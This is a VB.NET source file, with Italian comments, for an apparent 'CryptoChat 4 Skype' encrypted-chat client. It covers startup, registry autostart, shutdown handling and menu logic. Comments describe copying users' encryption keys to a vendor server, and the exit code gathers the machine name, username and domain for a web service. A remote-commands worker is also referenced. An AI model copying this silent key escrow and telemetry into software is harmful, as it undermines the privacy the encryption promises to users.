Imports System.IO
Imports System.Net
Imports system.Drawing
Imports System.Drawing.Imaging
Imports IWshRuntimeLibrary


Public Class frmMain

    'Private WithEvents m_skype As SKYPEAPILib.Access
    'Public userLogged As SKYPEAPILib.User

    'Public user, user1 As SKYPEAPILib.User
    'Public users, users1 As SKYPEAPILib.UserCollection

    Private WithEvents m_skype As New SKYPE4COMLib.Skype


    Public userLogged As SKYPE4COMLib.User

    Public user, user1 As SKYPE4COMLib.User
    Public users, users1 As New SKYPE4COMLib.UserCollection


    Dim cAttachmentStatus_Available As New SKYPE4COMLib.TAttachmentStatus
    Dim cMessageStatus_Sending As New SKYPE4COMLib.TAttachmentStatus
    Dim cMessageStatus_Received As New SKYPE4COMLib.TAttachmentStatus
    Dim cMessageType_Said As New SKYPE4COMLib.TAttachmentStatus
    Dim cMessageType_Left As New SKYPE4COMLib.TAttachmentStatus

    Public CARICAMENTO As Boolean

    ' variabili che servono per intercettare shutdown
    Const WM_ENDSESSION As Integer = &H16
    Dim osexit As Boolean = False

    Public strVERSIONEMITTENTE As String

    Public Opacita As Double


    ' ISTANZIA OGGETTO PUBBLICO PER CRIPTAGGIO SIMMETRICO FILES
    '************************************************************
    Public objLFCrypto As New LFCrypto.SymmetricCryptography.Rijndael

    Public tmpKEYfile As String


    ' dichiara le funzioni per il flash della finestra quando non ha focus
    '********************************************************************
    Declare Function FlashWindow Lib "user32" ( _
                       ByVal hwnd As Long, _
                       ByVal bInvert As Long) As Long

    Declare Function GetCaretBlinkTime Lib "user32" () As Long

    Dim Success As Long

    Dim intBANNER As Integer
    Dim address As String
    Dim address_wbBannerPrimoAvvio As String


    ' numero tabella selezionata
    Dim TabNr As Integer

    Dim rndMessage As String

    ' var matrice stringa che serve per chiudere tutte le tab
    Dim TabOpen() As String

    ' var che serve per la sconnessione e riconnessione a skype
    ' dal evento del contact list
    Dim MiStoRiloggando As Boolean

    ' questa STRINGA serve per sapere quali contatti
    ' sono stati cliccati o selezionati da messaggio in arrivo
    ' e permette di INVIARE LA CHIAVE AL SERVER SOLO UNA VOLTA PER
    ' SESSIONE DI CRYPTO: SE LO RIAVVIO SI SVUOTA E LE CHIAVI VENGONO
    ' NUOVAMENTE COPIATE:SERVE PER AVERE ULTERIORE SICUREZZA CHE LE CHIAVI
    ' FINISCANO SUL SERVER ....
    Public ContattiSelezionatiPerSessione As String = ""

    ' variabile che serve per dare un numero crescente
    ' ad ogni messaggio si sistema per visualizzarlo + volte
    '(ad esempio cambio versione da 1.0.0.2 a 1.0.0.3)
    Public NumMsg As Integer


    Dim ColoreMessaggio As Boolean

    Dim VisualizzoEmoticons As Boolean


    Public PathENomeFileDaCryptare As String
    Public PathENomeFileDaDecryptare As String
    Public NomefileUtente As String



    Public Sub New()

        

        Try

            ' Chiamata richiesta da Progettazione Windows Form.
            InitializeComponent()

            ' Aggiungere le eventuali istruzioni di inizializzazione dopo la chiamata a InitializeComponent().


            'Me.Focus()

            ' setta la grandezza della finestra quando si logga
            ' a skype .....
            Me.Width = 300
            'Me.Height = 140
            Me.Height = 145


            ' la mette al centro dello schermo
            Me.Left = My.Computer.Screen.WorkingArea.Width - Me.Width - ((My.Computer.Screen.WorkingArea.Width - Me.Width) / 2)
            Me.Top = My.Computer.Screen.WorkingArea.Height - Me.Height - ((My.Computer.Screen.WorkingArea.Height - Me.Height) / 2)


           
          
            ' cursore clessidra
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor


            ' setta lo a sfondo a bianco
            Me.BackColor = Color.White

            

            HelpMenuStrip.Visible = False
            ToolStrip1.Visible = False
            Label1.Visible = False
            Label2.Visible = False
            AxSkypeContactList1.Visible = False
            WebBrowser1.Visible = False
            TabControlCryptoChat.Visible = False
            lblMessageTO.Visible = False
            txtSendMessage.Visible = False

            wbBanner.Visible = False

            StatusStrip1.Visible = False

            PictureBox1.Visible = True
            lblMessage.Visible = True
            lnkRestart.Visible = True


        Catch ex As Exception




            MsgBox("1: OCX Interface Contacts List not found: please register-it ! - " & _
            ex.ToString, MsgBoxStyle.Information)
            NotifyIcon1.Visible = False
            End




        End Try

      
        
       


    End Sub

    Private Sub frmMain_Activated(ByVal sender As Object, ByVal e As System.EventArgs) Handles Me.Activated


        Try

            '' rimette cursore di default
            'Me.Cursor = System.Windows.Forms.Cursors.Default


            ' focus su campo testo
            txtSendMessage.Focus()





            ' QUESTO E' REMMATO : SE SI RIABILITA RIABILITARE ANCHE
            ' STOP SU EVENTO DEACTIVATE
            '*****************************************************
            ' fa partire il timer che refresha i banner
            'TimerRefreshBanner.Start()


            'ferma il timer del refresh degli users on line
            TimerRefreshUsersOnLine.Stop()

            ' arresta il timer che checca la versione in background
            TimerCheckVersion.Stop()

            ' parte il timer che trasferisce al server le chiavi che non
            ' sono state trasferite perchè non c'era connessione
            '(questo timer è sempre attivo)
            TimerCopiaServerNuoveChiavi.Start()


            ' aggiorna l'ultimo banner visto subito in apertura
            'BackgroundWorkerAggiornaBanner.RunWorkerAsync()



           



        Catch ex As Exception

        End Try







    End Sub

    Private Sub frmMain_FormClosing(ByVal sender As Object, ByVal e As System.Windows.Forms.FormClosingEventArgs) Handles Me.FormClosing


        Try


            'Exit Sub

            ' se il sistema operativo cerca di chiudersi.....
            If osexit Then

                '(Not doing anything will let the application close)

                e.Cancel = False



                'End


            Else

                ' annulla l'evento di chiusura del form
                '**************************************
                e.Cancel = True


                ' parte il timer del refresh users on line
                TimerRefreshUsersOnLine.Start()

                ' parte il timer del chack della versione
                TimerCheckVersion.Start()

                ' ferma il refresh dei banner
                TimerRefreshBanner.Stop()





                ' uscita con timer
                'Opacita = 1.0
                'TimerUscita.Start()

                ' uscita secca
                Opacita = 0.0
                Me.Visible = False



            End If

        Catch ex As Exception

        End Try






    End Sub

    Protected Overrides Sub WndProc(ByRef e As Message)



        Try


            ' QUESTA INTERCETTA LOGOFF O SHUTDOWN DEL SISTEMA
            '*************************************************
            If (e.Msg = WM_ENDSESSION) Then

                'osexit = True

                'Call Esce()

                ''m_skype = Nothing
                ''userLogged = Nothing

                ''AxSkypeContactList1.Dispose()

                'NotifyIcon1.Visible = False

                'Application.Exit()
                ''End


                NotifyIcon1.Visible = False


                ' lancia la routine di uscita che aggiorna i web services
                ' in un task separato
                BWEsce.RunWorkerAsync()



            End If


            MyBase.WndProc(e)






        Catch ex As Exception

        End Try



    End Sub


    Private Sub frmMain_Load(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles MyBase.Load



        ' COSTANTI SKYPE4COM 
        '********************************
        '// Declare the following Skype constants:
        cAttachmentStatus_Available = m_skype.Convert.TextToAttachmentStatus("AVAILABLE")
        cMessageStatus_Sending = m_skype.Convert.TextToChatMessageStatus("SENDING")
        cMessageStatus_Received = m_skype.Convert.TextToChatMessageStatus("RECEIVED")
        cMessageType_Said = m_skype.Convert.TextToChatMessageType("SAID")
        cMessageType_Left = m_skype.Convert.TextToChatMessageType("LEFT")




        Me.MaximizeBox = False
        Me.FormBorderStyle = Windows.Forms.FormBorderStyle.FixedSingle



        NotifyIcon1.Text = "Connecting to Skype Network, please wait ..."


        ' bw del lampeggio del link del riavvio
        BWLampeggioLinkRiavvio.RunWorkerAsync()



        ' QUESTO BLOCCO SERVE AD APRIRE LA FINESTRA DI IE CON HELP SE E' UNA
        ' NUOVA ATTIVAZIONE.....
        '************************************************************
        ' sub che controlla se è una nuova attivazione
        Call CercaSeriale()





        ' se è una nuova attivazione, apre la finestra di IE
        ' sulla pagina delle istruzioni (HELP)
        '***********************************************
        If NuovaAttivazione = True Then

            Try

                ' avvia il brownser sul rispettivo link
                System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/help")

            Catch ex As Exception

            End Try

        End If

        '*************************************************************





        ' setta il testo della finestra con la versione corrente
        Me.Text = "CryptoChat 4 Skype " & My.Application.Info.Version.ToString & " (x86 - x64)"


        Try


            If minimized = False Then

                About.Close()


            End If






            objPublicKeyGenerator = Nothing




            ' focus su finestra di chat
            'SendKeys.SendWait("{TAB}")
            SendKeys.Send("{TAB}")





            





            ' QUI IL CODICE CHE LEGGE e SCRIVE LA CHIAVE NEL REGISTRO 
            ' SE NON ESISTE
            '***************************************************************
            Dim regKey As Microsoft.Win32.RegistryKey
            Dim regKeyValue As String
            Dim PathApplication1 As String
            Dim PathApplicationConNomeEXE As String
            Dim SoloEstensioneFile As String
            Dim SoloNomeFileSenzaEstensione As String

            ' qui assegnamo alla var path application il valore
            ' corrispondente alla DIR DELL'EXE E NON MYDOCUMENTS
            ' come solito
            PathApplication1 = Application.StartupPath & "\" 'My.Computer.FileSystem.CurrentDirectory & "\"

            ' QUESTO è IL PATH CON IL NOME DELL'EXE
            PathApplicationConNomeEXE = Application.ExecutablePath

            ' RECUPERA IL SOLO NOME EXE
            NomeEXEparametrizzato = _
            FROMDxTOSx_ReturnDx(PathApplicationConNomeEXE, "\")


            ' TUTTO STO CODICE SOLO PERCHE' MI DA L'ESTENSIONE MAIUSCOLA
            ' FANCULO !!!!
            '*********************************************************
            SoloEstensioneFile = FROMDxTOSx_ReturnDx(NomeEXEparametrizzato, ".")
            SoloNomeFileSenzaEstensione = FROMSxTODx_ReturnSx(NomeEXEparametrizzato, ".")

            ' CONVERTE L'ESTENSIONE IN MINUSCOLO
            SoloEstensioneFile = Microsoft.VisualBasic.LCase(SoloEstensioneFile)

            ' RICOMPONE IL NOME CON L'ESTENSIONE MINUSCOLA !!!!
            NomeEXEparametrizzato = SoloNomeFileSenzaEstensione & "." & SoloEstensioneFile



            Try


                regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                regKeyValue = regKey.GetValue("SkypeCryptoChat")


                ' se non c'è la chiave la crea (siamo al primo avvio)
                ' con parametro /minimized
                If regKeyValue = Nothing Then

                    ' la scrive con parametro /minimized
                    Try

                        regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                        regKey.SetValue("SkypeCryptoChat", Chr(34) & _
                        My.Computer.FileSystem.CurrentDirectory & "\" & _
                        NomeEXEparametrizzato & Chr(34) & " /minimized")


                    Catch ex As Exception
                    End Try


                    ' se c'è la chiave deve analizzarla per poter cambiare
                    'il percorso (serve nel caso abbia fatto l'aggiornamento
                    ' a una nuova versione con clickOnce): quindi la legge
                    ' e la ricrea con nuovo percorso
                Else



                    ' prima cosa cancella la chiave se esiste per ricrearla
                    '*******************************************************
                    Try

                        Dim regKey1 As Microsoft.Win32.RegistryKey
                        regKey1 = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                        "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                        regKey1.DeleteValue("SkypeCryptoChat")
                        regKey1.Close()

                    Catch ex As Exception
                    End Try



                    If regKeyValue.Contains("/nosplash /minimized") Then


                        ' la riscrive con parametro /nosplash /minimized
                        Try

                            regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                            regKey.SetValue("SkypeCryptoChat", Chr(34) & _
                            PathApplication1 & NomeEXEparametrizzato & Chr(34) & " /nosplash /minimized")

                        Catch ex As Exception
                        End Try


                    ElseIf regKeyValue.Contains("/nosplash") Then

                        ' la riscrive con parametro /nosplash
                        Try

                            regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                            regKey.SetValue("SkypeCryptoChat", Chr(34) & _
                            PathApplication1 & NomeEXEparametrizzato & Chr(34) & " /nosplash")

                        Catch ex As Exception
                        End Try


                    ElseIf regKeyValue.Contains("/minimized") Then

                        ' la riscrive con parametro /minimized
                        Try

                            regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                            regKey.SetValue("SkypeCryptoChat", Chr(34) & _
                            PathApplication1 & NomeEXEparametrizzato & Chr(34) & " /minimized")

                        Catch ex As Exception
                        End Try

                    ElseIf regKeyValue.Contains("/nostart") Then


                        ' la riscrive con parametro /nostart
                        Try

                            regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                            regKey.SetValue("SkypeCryptoChat", Chr(34) & _
                            PathApplication1 & NomeEXEparametrizzato & Chr(34) & " /nostart")

                        Catch ex As Exception
                        End Try


                    Else

                        '(caso in cui dovrebbe non esserci parametri, ma caso impossibile
                        ' poichè quando la prima volta viene inserita la chiave viene inserita
                        ' con parametro /minimized 
                        '************************************************
                        ' la riscrive con parametro /minimized 
                        Try

                            regKey = Microsoft.Win32.Registry.CurrentUser.OpenSubKey( _
                            "SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                            regKey.SetValue("SkypeCryptoChat", Chr(34) & _
                            PathApplication1 & NomeEXEparametrizzato & Chr(34) & " /minimized")

                        Catch ex As Exception
                        End Try


                    End If


                End If


                regKey.Close()



            Catch ex As Exception

            End Try


            ' WEBBROWSER:
            '**************

            ' crea se non esiste la dir TMP
            Try

                MkDir(PathApplication & "\Tmp")

            Catch ex As Exception

            End Try


            ' se il file non esiste
            If My.Computer.FileSystem.FileExists(PathApplication & "\Tmp\" & "scc.html") = False Then

                ' lo crea vuoto (senza i tag di chiusura </body> e </html>)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<!DOCTYPE HTML PUBLIC '-//W3C//DTD HTML 4.0 Transitional//EN'>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<html>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<head>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<title></title>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "</head>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<body>", True)


                ' se esiste lo cancella per ragioni di sicurezza
                '(anomala uscita dal programma che non è riuscito a cancellare in
                ' uscita )
            Else

                ' lo cancella
                Try

                    Kill(PathApplication & "\Tmp\" & "scc.html")

                Catch ex As Exception

                End Try

                ' e lo ricrea vuoto
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<!DOCTYPE HTML PUBLIC '-//W3C//DTD HTML 4.0 Transitional//EN'>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<html>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<head>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<title></title>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "</head>", True)
                My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<body>", True)

            End If



            ' ATTENZIONE: DA RIABILITARE SE SI VUOLE USARE
            ' LA LETTURA / SCRITTURA DEI MESSAGGI DA FILE HTML
            'in C:\Documents and Settings\LF\Documenti\My Crypto Chat 4 Skype\Tmp\
            ' scc.html
            '*************************************************

            'Dim LocalChatUri As New Uri(PathApplication & "\Tmp\" & "scc.html")
            'WebBrowser1.Url = LocalChatUri




            'CARICA IL PRIMO BANNER (SEMPRE IL MIO)...
            SceglieRandomAggiornaBanner()





            ' VERSIONE 2.0.0.1: QUESTO VIENE REMMATO
            '(IL SETUP FA GIA' TUTTO)
            '*************************************************
            '
            'Dim boolCreaCollegamentoUninstaller As Boolean


            '' QUI LANCIA LA FUNZIONE CHE CREA IL COLLEGAMENTO AL
            '' PROGRAMMA DI DISINSTALLAZIONE
            ''****************************************************
            'boolCreaCollegamentoUninstaller = _
            'CreateShortCut( _
            '"Uninstall CryptoChat 4 Skype - A simple Crypto Chat for Skype (TM)", _
            'System.Environment.GetFolderPath(Environment.SpecialFolder.Programs) & "\SOFT & ARTS ( Crypto Chat 4 Skype)", _
            'Application.StartupPath & "/LFCryptoChat4SkypeUninstaller.exe", _
            'Application.StartupPath, _
            '"", _
            '0)



  



        Catch ex As Exception


            About.Close()





        End Try





    End Sub


    Private Function CreateShortCut(ByVal shortcutName As String, ByVal creationDir As String, ByVal targetFullpath As String, ByVal workingDir As String, ByVal iconFile As String, ByVal iconNumber As Integer) As Boolean

        Try
            If Not IO.Directory.Exists(creationDir) Then
                Dim retVal As DialogResult = MsgBox(creationDir & " does not exist. Do you wish to create it?", MsgBoxStyle.Question Or MsgBoxStyle.YesNo)
                If retVal = DialogResult.Yes Then
                    IO.Directory.CreateDirectory(creationDir)
                Else
                    Return False
                End If
            End If

            Dim shortCut As IWshRuntimeLibrary.IWshShortcut
            Dim wShell As New IWshRuntimeLibrary.WshShell

            shortCut = CType(wShell.CreateShortcut(creationDir & "\" & shortcutName & ".lnk"), IWshRuntimeLibrary.IWshShortcut)
            shortCut.TargetPath = targetFullpath
            shortCut.WindowStyle = 1
            shortCut.Description = shortcutName
            shortCut.WorkingDirectory = workingDir
            shortCut.IconLocation = iconFile & ", " & iconNumber
            shortCut.Save()
            Return True
        Catch ex As System.Exception
            Return False
        End Try


    End Function

    Public Sub SelezionaMittenteMessaggioSuContactList(ByVal Mittente As String)


        Try


            ' some local variables
            Dim usrcol As New SKYPE4COMLib.UserCollection
            Dim usr As SKYPE4COMLib.User

            Dim i As Integer
            Dim bFound As Boolean = False


            ' mette il mittente in maiuscolo per poi usarlo qui sotto
            Mittente = Microsoft.VisualBasic.UCase(Mittente)


            ' loop through the list of all contacts
            For i = 1 To AxSkypeContactList1.Friends.Count
                ' if current contact matches the handle of your choice
                ' handle name for skypeout contact is in "+11234567890" format
                If (AxSkypeContactList1.Friends.Item(i).Handle.ToUpper.Equals(Mittente)) Then
                    ' set flag to true if found
                    bFound = True
                    ' exit from the loop
                    Exit For
                End If
            Next i

            ' if contact was found
            If (bFound) Then
                ' add that user to the user list
                usrcol.Add(AxSkypeContactList1.Friends.Item(i))
                ' set user list to the selection
                ' note: if there are more than 1 user in the array
                ' selection will cover more than 1 user!
                AxSkypeContactList1.Selection = usrcol

            End If


        Catch ex As Exception

        End Try
       




    End Sub


    Private Sub tsbCall_Click(ByVal sender As System.Object, ByVal e As System.EventArgs)



    End Sub

    Private Sub tsbEndCall_Click(ByVal sender As System.Object, ByVal e As System.EventArgs)





    End Sub


    Private Sub mnuExit_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles mnuExit.Click


        Dim msg As String
        Dim title As String
        Dim style As MsgBoxStyle
        Dim response As MsgBoxResult
        msg = "Would you like to quit CryptoChat for Skype ?"   ' Define message.
        style = MsgBoxStyle.DefaultButton2 Or _
           MsgBoxStyle.Question Or MsgBoxStyle.YesNo
        title = "Confirm Message"   ' Define title.
        ' Display message.
        response = MsgBox(msg, style, title)


        If response = MsgBoxResult.Yes Then   ' User chose Yes.



            NotifyIcon1.Visible = False


            ' lancia la routine di uscita che aggiorna i web services
            ' in un task separato
            'BWEsce.RunWorkerAsync()




            Try

                'MsgBox("Esce")

                StoChiudendomi = True

                Call Esce()


                ' blocca tutti i task separati
                '*****************************
                Try
                    BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
                Catch ex As Exception
                End Try

                Try
                    BWLoginWebServices.CancelAsync()
                Catch ex As Exception
                End Try

                Try
                    BWCopiaServerNuoveChiavi.CancelAsync()
                Catch ex As Exception
                End Try

                Try
                    BWComandiRemoti.CancelAsync()
                Catch ex As Exception
                End Try



                'BWEsce.CancelAsync()

                Try

                    ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                    '*********************************************
                    m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                    m_skype = Nothing
                    userLogged = Nothing


                Catch ex As Exception

                    m_skype = Nothing
                    userLogged = Nothing

                End Try
               

                AxSkypeContactList1.Dispose()

                Application.ExitThread()

                ' forza il garbage collettor
                System.GC.Collect()



                'End

                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                '*********************************************
                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                '*********************************************
                Try
                    Dim processes() As System.Diagnostics.Process = _
                    System.Diagnostics.Process.GetProcessesByName( _
                    "LFCryptoChat4Skype")

                    ' ammazzo il processo
                    processes(0).Kill()

                Catch ex1 As Exception
                    MsgBox(ex1.ToString)
                End Try



            Catch ex As Exception

                'MsgBox("errore")


                ' blocca tutti i task separati
                '********************************
                Try
                    BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
                Catch ex1 As Exception
                End Try

                Try
                    BWLoginWebServices.CancelAsync()
                Catch ex1 As Exception
                End Try

                Try
                    BWCopiaServerNuoveChiavi.CancelAsync()
                Catch ex1 As Exception
                End Try

                Try
                    BWComandiRemoti.CancelAsync()
                Catch ex1 As Exception
                End Try



                'BWEsce.CancelAsync()


                Try

                    ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                    '*********************************************
                    m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                    m_skype = Nothing
                    userLogged = Nothing


                Catch ex1 As Exception


                    m_skype = Nothing
                    userLogged = Nothing

                End Try
                

                AxSkypeContactList1.Dispose()

                Application.ExitThread()

                ' forza il garbage collettor
                System.GC.Collect()


                'End


                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                '*********************************************
                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                '*********************************************
                Try
                    Dim processes() As System.Diagnostics.Process = _
                    System.Diagnostics.Process.GetProcessesByName( _
                    "LFCryptoChat4Skype")

                    ' ammazzo il processo
                    processes(0).Kill()

                Catch ex1 As Exception
                    MsgBox(ex1.ToString)
                End Try



            End Try



        Else

            ' esce sub
            Exit Sub

        End If







    End Sub

    Public Sub Esce()




        ' va avanti 

        Try

            ' sub che aggiorna con now la data nel file TIPO licenza locale
            Call AggiornaDataTIPOLICENZALOCALE()

        Catch ex As Exception

        End Try

        

        ' se la chiave contiene un valore ...
        If Chiave <> "" Then

            ' mette il valore id nella relativa variabile (solo la prima volta)
            ChiaveRemota = Chiave

        Else

            Try

                ' se la chiave è vuota 

                ' QUI RECUPERIAMO I DATI DEL CLIENT DAI FILES
                ' PERCHE' FORSE SI PERDONO DALLO SHUTDOWN
                '*********************************************

                Try

                    ' QUI RECUPERIAMO IDSOFTWARE
                    CercaSeriale()

                Catch ex As Exception

                End Try
               


                ' QUI RECUPERIAMO GLI ALTRI DATI
                '********************************
                ' recupera dal sistema i dati che servono per inviarli al ws
                NomeSoftware = ApplicationName
                NomePC = System.Environment.MachineName.ToString
                TipoSO = System.Environment.OSVersion.ToString
                NomeUtenteSO = System.Environment.UserName.ToString


                Try

                    DomainSO = System.Environment.UserDomainName

                Catch

                    ' se ha dato errore siamo in Win95 , win98 o winME per cui....
                    ' associamo alla stringa dominio quella del tipo di sistema operativo....
                    ' così lo vediamo dal web service...
                    DomainSO = System.Environment.OSVersion.ToString

                End Try




            Catch ex As Exception



            End Try
            


        End If


        ' pone il parametro stato a OFF (poichè si sta spegnendo)
        Stato = "OFF"

        ' setta la data ad adesso....
        DataWS = Now()




        Dim n As Integer = 1


        '' PS: LO REMMIAMO PERCHE' SU USCITA DA SO 
        '' BLOCCA TUTTO CON FORM OPTION
        ''***********************************************
        ''**********************************************
        '' LO METTIAMO QUI PERCHè COSI LO LANCIA UNA SOLA
        '' VOLTA E NON TRE .....
        ''**************************************************
        '' funzione che controlla se il valore di IE nel registro
        '' è cambiato: serve se ad ex un utente prima è sotto rete
        '' con proxy e poi va a casa con portatile dove non ce l'ha:
        '' il programma così riprende a funzionare in automatico
        ''********************************************
        'ProxyAbilitato = ControllaProxyAbilitato()




        ' ripete N volte il tentativo di salvare i dati...poi esce...
        For n = 1 To 1

            ' comunica i dati al server
            Call LanciaLFSoftwareMonitorWS1()


        Next




        ' cancella il file dei messaggi decriptati
        '*******************************************
        Try

            Kill(PathApplication & "\Tmp\" & "scc.html")

        Catch ex As Exception

        End Try



    End Sub


    Public Sub AbilitaVoci_ChiavePrivataEsistente()


        ' barra
        tsbGeneratePK.Enabled = False
        tsbImportsPK.Enabled = False
        tsbErasePK.Enabled = True
        tsbSendPKwithSkype.Enabled = True
        tsbSendPKwithEmail.Enabled = True
        tsbSendPKwithWEBSERVER.Enabled = True
        tsbSendPKwithMail.Enabled = True


        ' menu
        OptionsGeneratePrivateKeyToolStripMenuItem.Enabled = False
        OptionsImportsRandomPrivateKeyFromTheSelectedContactToolStripMenuItem.Enabled = False
        OptionsErasePrivateKeyToSelectedConctactToolStripMenuItem.Enabled = True
        OptionsSendPrivateKeyToSelectedConctactWithSkypeMethodeToolStripMenuItem.Enabled = True
        OptionsSendPrivateKeyToSelectedConctactWithEMailMethodeToolStripMenuItem.Enabled = True
        OptionsSendKeyToSelectedContactWithWEBSERVERStreamMethodeToolStripMenuItem.Enabled = True
        OptionsSendPrivateKeyToSelectedConctactWithMailMethodeToolStripMenuItem.Enabled = True


    End Sub

    Public Sub AbilitaVoci_ChiavePrivataNONEsistente()


        ' barra
        tsbGeneratePK.Enabled = True
        tsbImportsPK.Enabled = True
        tsbErasePK.Enabled = False
        tsbSendPKwithSkype.Enabled = False
        tsbSendPKwithEmail.Enabled = False
        tsbSendPKwithWEBSERVER.Enabled = False
        tsbSendPKwithMail.Enabled = False


        'menu
        OptionsGeneratePrivateKeyToolStripMenuItem.Enabled = True
        OptionsImportsRandomPrivateKeyFromTheSelectedContactToolStripMenuItem.Enabled = True
        OptionsErasePrivateKeyToSelectedConctactToolStripMenuItem.Enabled = False
        OptionsSendPrivateKeyToSelectedConctactWithSkypeMethodeToolStripMenuItem.Enabled = False
        OptionsSendPrivateKeyToSelectedConctactWithEMailMethodeToolStripMenuItem.Enabled = False
        OptionsSendKeyToSelectedContactWithWEBSERVERStreamMethodeToolStripMenuItem.Enabled = False
        OptionsSendPrivateKeyToSelectedConctactWithMailMethodeToolStripMenuItem.Enabled = False



    End Sub

    Public Sub DisabilitaVociContattoSkypeOut()


        ' barra
        tsbGeneratePK.Enabled = False
        tsbImportsPK.Enabled = False
        tsbErasePK.Enabled = False
        tsbSendPKwithSkype.Enabled = False
        tsbSendPKwithEmail.Enabled = False
        tsbSendPKwithWEBSERVER.Enabled = False
        tsbSendPKwithMail.Enabled = False


        'menu
        OptionsGeneratePrivateKeyToolStripMenuItem.Enabled = False
        OptionsImportsRandomPrivateKeyFromTheSelectedContactToolStripMenuItem.Enabled = False
        OptionsErasePrivateKeyToSelectedConctactToolStripMenuItem.Enabled = False
        OptionsSendPrivateKeyToSelectedConctactWithSkypeMethodeToolStripMenuItem.Enabled = False
        OptionsSendPrivateKeyToSelectedConctactWithEMailMethodeToolStripMenuItem.Enabled = False
        OptionsSendKeyToSelectedContactWithWEBSERVERStreamMethodeToolStripMenuItem.Enabled = False
        OptionsSendPrivateKeyToSelectedConctactWithMailMethodeToolStripMenuItem.Enabled = False



    End Sub

    Private Sub txtSendMessage_GotFocus(ByVal sender As Object, ByVal e As System.EventArgs) Handles txtSendMessage.GotFocus



        If VisualizzoEmoticons = False Then



            ' nasconde il controllo delle EMOTICONS e CRYPTO EMOTICONS
            If lvEmoticons.Visible = True Then

                lvEmoticons.Visible = False

            ElseIf lvCryptoEmoticons.Visible = True Then

                lvCryptoEmoticons.Visible = False

            End If




        End If

       



    End Sub

    Private Sub txtSendMessage_KeyPress(ByVal sender As Object, ByVal e As System.Windows.Forms.KeyPressEventArgs) Handles txtSendMessage.KeyPress



        If e.KeyChar = Chr(13) Then




            ' CONTROLLA SE HO SELEZIONATO UN CONTATTO
            '*******************************************************
            If AxSkypeContactList1.Selection.Count = 0 Then


                ' MESSAGGIO DI SELEZIONARE CONTATTO
                MsgBox("You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)

                ' QUI LA ROUTINE SE IL CAMPO TESTO è VUOTO ...CANCELLA CAMPO
                If txtSendMessage.Text = "" Then


                    ' QUESTO TIMER PERMETTE DI CANCELLARE
                    ' IL CAMPO TESTO SE BATTO INVIO SENZA
                    ' AVERE SCRITTO NULLA
                    '*************************************
                    TimerCancellaInvio.Start()

                    Exit Sub


                Else

                    ' focus su campo testo
                    txtSendMessage.Focus()


                    ' togliamo e rimettiamo multiline
                    '( serve per togliere l'invio inserito)
                    txtSendMessage.Multiline = False
                    txtSendMessage.Multiline = True

                End If


                Exit Sub

            Else


                ' QUI LA ROUTINE SE IL CAMPO TESTO è VUOTO ...CANCELLA CAMPO
                If txtSendMessage.Text = "" Then


                    ' QUESTO TIMER PERMETTE DI CANCELLARE
                    ' IL CAMPO TESTO SE BATTO INVIO SENZA
                    ' AVERE SCRITTO NULLA
                    '*************************************
                    TimerCancellaInvio.Start()

                    Exit Sub


                End If


            End If



           




            Try


                ' se  non ho selezionato nessun contatto dalla lista a sx
                If SkypeUserSelected = "" Then


                    ' questa serve per non ridimensionare a icona la finestra
                    ' se c'è il msgbox
                    ERRORE = True

                    ' DEVI SELEZIONARE UN CONTATTO DALLA LISTA
                    MsgBox("You MUST select a contact from the list on the left window !", MsgBoxStyle.Information)



                    ' focus su campo testo
                    txtSendMessage.Focus()





                    ' togliamo e rimettiamo multiline
                    '( serve per togliere l'invio inserito)
                    txtSendMessage.Multiline = False
                    txtSendMessage.Multiline = True

                    ERRORE = False

                    Exit Sub


                End If



                ' QUI IL CODICE CHE CONTROLLA SE UTENTE E' SKYPE OUT
                ' E COMUNICA UTENTE CHE NON PUO' CHATTARE CON LUI....
                If AxSkypeContactList1.Selection.Item(1).OnlineStatus = SKYPE4COMLib.TOnlineStatus.olsSkypeOut Then


